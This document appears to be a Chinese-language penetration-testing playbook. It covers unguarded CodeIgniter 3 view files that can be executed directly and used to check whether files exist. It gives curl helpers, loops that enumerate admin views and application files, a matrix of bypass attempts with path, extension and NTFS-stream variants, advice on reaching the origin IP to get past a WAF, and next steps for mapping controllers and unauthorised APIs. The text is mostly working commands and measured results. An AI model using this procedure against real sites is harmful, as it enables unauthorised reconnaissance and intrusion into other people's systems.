# CI3 `application/views/**.php` 缺 BASEPATH 守卫：视图模板零凭据直执行 + 文件存在性 oracle

## 1. 前置条件（三条同时成立才成立）

1. **目标是 CodeIgniter 3**：`/index.php` 可访问、Cookie 出现 `ci_session`、`X-Powered-By: PHP/8.x`、404 页为 CI3 风格。
2. **服务器对"磁盘上已存在的文件"不做重写**，直接交 PHP 执行。三种典型配置都是这个语义：
   - IIS / Azure App Service `web.config`（本例）：
     ```xml
     <rule name="CI3 Clean URLs">
       <match url=".*" />
       <conditions logicalGrouping="MatchAll">
         <add input="{REQUEST_FILENAME}" matchType="IsFile" negate="true" />
         <add input="{REQUEST_FILENAME}" matchType="IsDirectory" negate="true" />
       </conditions>
       <action type="Rewrite" url="index.php/{R:1}" />
     </rule>
     ```
     `IsFile negate=true` ⇒ 只有**不存在**的路径才被重写，存在的文件裸奔交给 PHP。
   - Apache CI3 默认 `.htaccess`：`RewriteCond %{REQUEST_FILENAME} !-f` 同理。
   - nginx `try_files $uri $uri/ /index.php` 同理（存在的 .php 直接进 PHP-FPM）。
3. **目标文件自身缺 `defined('BASEPATH') or exit('No direct script access allowed');`**。
   CI3 官方自带的 `application/views/errors/**` 都有这行；**开发者手写的 `application/views/admin/*.php` 极易漏写**。
   ⇒ 隔离完全是"文件级"的，不是"目录级"的，所以必须逐文件验证。

## 2. 三条基线（缺一不可，先建基线后判定）

```bash
T='https://<target>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
p(){ curl -sk --noproxy '*' -A "$UA" -o /dev/null -w "%{http_code}|%{size_download}\n" "$1"; }
```

| # | 请求 | 期望 | 含义 |
|---|------|------|------|
| A | `GET /application/config/database.php` | `200|31`，正文 `No direct script access allowed` | **存在且有守卫**的基线（本项证明没有配置泄露） |
| B | `GET /application/views/__nope__.php` | `404|16`，正文 `File not found.` | **不存在**的基线 |
| C | `GET /application/views/admin/dashboard.php` | `200` + 上百字节 HTML 骨架 | **存在且无守卫** ⇒ 直执行成立 |

> 基线 A 必须先做。如果 A 返回的是 404 或 403，说明 `/application/` 被服务器整体 deny 或重写规则不同，本条不适用。

## 3. 判据表（把 200/404 变成可复现的二分）

| 观察 | 结论 |
|---|---|
| `200` + 31 字节 `No direct script access allowed` | 文件**存在**，被 BASEPATH 守卫挡住（零泄露） |
| `200` + 100~1000 字节 HTML/文本，含 `X-Powered-By: PHP/*` | 文件**存在**且**无守卫** → 匿名直执行，内容可读 |
| `404` + 16 字节 `File not found.` | 文件**不存在** |
| `404` + 约 153 字节（变体路径/大写扩展名） | 文件**不存在** |
| `403` + 15 字节 `Access denied.`（大写 `.PHP` 等） | 文件**存在**（第二个 oracle：扩展名规则先于执行拒绝） |
| `200` 但正文是站点首页 / SPA 外壳 | 假阳性：被 rewrite 到 index.php，非直执行 |

**"是 PHP 执行而非静态直出"的判据**（关键，避免把静态 HTML 误判为漏洞）：
- 响应头有 `X-Powered-By: PHP/<版本>`；
- 正文在第一个未赋值的模板变量处被**截断**（例如停在 `<a href="`），这是 PHP 渲染到一半遇 undefined variable 的典型形态，静态文件不会这样；
- 同类文件字节数两两不同（156 / 317 / 727 / 614 …），是模板结构差异而非统一兜底页。

## 4. 批量枚举后台视图

```bash
for f in dashboard login payments kyc tickets reports templates employees subscribers balance \
         events commissions staking loans earn plans prices blogs settings banners notifications \
         deposit withdraw orders wallet profile trades levels; do
  printf '%-14s ' "$f"; p "$T/application/views/admin/$f.php"
done
```

实测结果（Azure App Service / PHP 8.4.27）：28/28 全部 `200`，无一返回 31B 守卫体；
字节数区间 138~727（dashboard 156 / login 317 / trade 727 / deposit 614 / loans 548 / reports 270 / settings 256 / orders 138）。
无守卫的视图正文是后台页面 HTML 骨架（DOCTYPE/head/meta/link 或 `<div class="container-fluid">` 片段），
其中 `deposit` / `loans` / `trades` 三个视图还带 `<form name="form1" method="get">` + `name="user_id" placeholder="Mobile NO / Name / Referral Code"` 之类字段语义。

**反向对照（必做，排除"整个 views 目录被放行"的误读）**：
```bash
p "$T/application/views/errors/html/error_db.php"    # → 200|31 「No direct script access allowed」
```
同目录树、同 PHP 执行路径，但该文件自带守卫 → 证明隔离是**文件级**的，不是目录级。

## 5. 扩展到任意 `/application/**` 文件的存在性 oracle

```bash
for f in config/config.php config/routes.php config/autoload.php \
         controllers/admin/Dashboard.php models/Admin_model.php \
         helpers/general_helper.php libraries/Pagination.php core/MY_Controller.php; do
  printf '%-34s ' "$f"; p "$T/application/$f"
done
```
- `31B` ⇒ 存在且有守卫
- `200` + HTML/文本 ⇒ 存在且无守卫（可直接读）
- `404|16` ⇒ 不存在

实测：`config/` 下 13 个 .php 全部 `200|31`（同一 md5，字节级零泄露），
`models/` `helpers/` `libraries/` `core/` 同为 31B ⇒ **"靠这条链取 DB 口令"的路线本轮证否**。

## 6. 反向验证：绕过矩阵（全部为阴性，别重复踩）

对 `application/config/database.php` 与 views 路径做过以下变换，**均未吐出源码**：

- 路径归一化：`/APPLICATION/...`、`//application//views//admin//dashboard.php`、`/./application/...`、`/x/../application/...`
  → 仍 `200|156`（能命中文件，但绕不了文件内 `exit`）
- 扩展名变体 17 种：`.php/`、`.php/.`、`Database.php`、`%2e/`、`%2Ephp`、`.ph%70`、`.phps`、`.php5`、`.phtml`、`.phar`、
  `.bak`/`.old`/`~`/`.swp`/`.dist`/`.sample`、尾点、`;.txt` → 全部 `200|31` 或 `404|153`
- NTFS / Windows 特性：`::$DATA`、`::$data`、`::$INDEX_ALLOCATION`、`::DATA`、`:.txt`、`%3A%3A%24DATA` → 全 `404|153`
- 大写扩展名：`/application/views/admin/DASHBOARD.PHP` → `403|15 "Access denied."`；`zzz.PHP` → `404|16`
  ⇒ 403 反而构成第二个"文件存在"oracle，可交叉复核。

## 7. 内容敏感度自检（如实标注，别夸大）

```bash
grep -lic 'password\|secret\|api_key\|token\|smtp\|twilio\|private\|wallet_address\|secret_key' views/*.php
```
→ 26 个视图全部 0 命中；邮箱 / http(s) URL / 0x 长地址也 0 命中。
**只泄露后台界面结构与字段名**（有哪些业务模块：trades/deposit/withdraw/loans/staking/kyc/tickets/reports/employees/subscribers/settings…），
不含凭据、密钥、session 或用户 PII。

## 8. 影响与下一步

- **已证实**：任意匿名者一次请求即可确认某后台视图存在并读到其 HTML 骨架 → 后台菜单/模块清单/表单字段语义白送；同一手法可判定任意 `/application/**` 下 `.php` 是否存在，构成零凭据文件枚举 oracle。
- **未证实**（不要写进报告当结论）：无 DB 凭据、无密钥、无 session、无代码执行。`config/` 等五目录全部被文件内守卫挡住。
- **下一步值得做的**：
  1. 用 oracle 枚举 `application/controllers/**`、`models/**`，把后台完整功能图与类名拉全（类名常直接暴露业务语义）；
  2. 若某个控制器文件**也缺守卫**（少数开发者会漏），直接执行可能触发未初始化依赖报错，反而泄露绝对路径与调用栈；
  3. 把枚举出的视图名/表单字段与前端 JS、API 路由交叉比对，找未授权 JSON 接口（本条只解决"看得见"，取数要靠接口）。

## 9. 常见失败原因（排查顺序）

1. **走了代理**：平台 mitm/HTTP 代理会改写响应或注入拦截页 → 全是 200 假阳性或 000 假阴性。必须 `--noproxy '*'`。
2. **`/application/` 被整体 deny**：基线 A 返回 403/404 → 本条不适用，转去找公开入口。
3. **站点是 CI4 而非 CI3**：CI4 的 `app/Views/` 目录结构与守卫机制不同（用 `defined('SYSTEMPATH')` / namespace），判据别硬套；CI4 有 DebugBar 另一条链。
4. **重写规则把所有路径（含已存在文件）都打到 index.php**：此时 `GET /application/views/admin/x.php` 返回的是应用首页 → 看字节数是否等于首页，别当命中。
5. **CDN/WAF 前置**：`/application/*` 可能被 WAF 直接 403/挑战页，需先拿源站 IP 用 `--resolve` 直连复核。
6. **只测了 `dashboard.php` 一个文件**：守卫是文件级，必须逐个测；同目录下有守卫的 `errors/**` 会给出 31B，别据此否定整条链。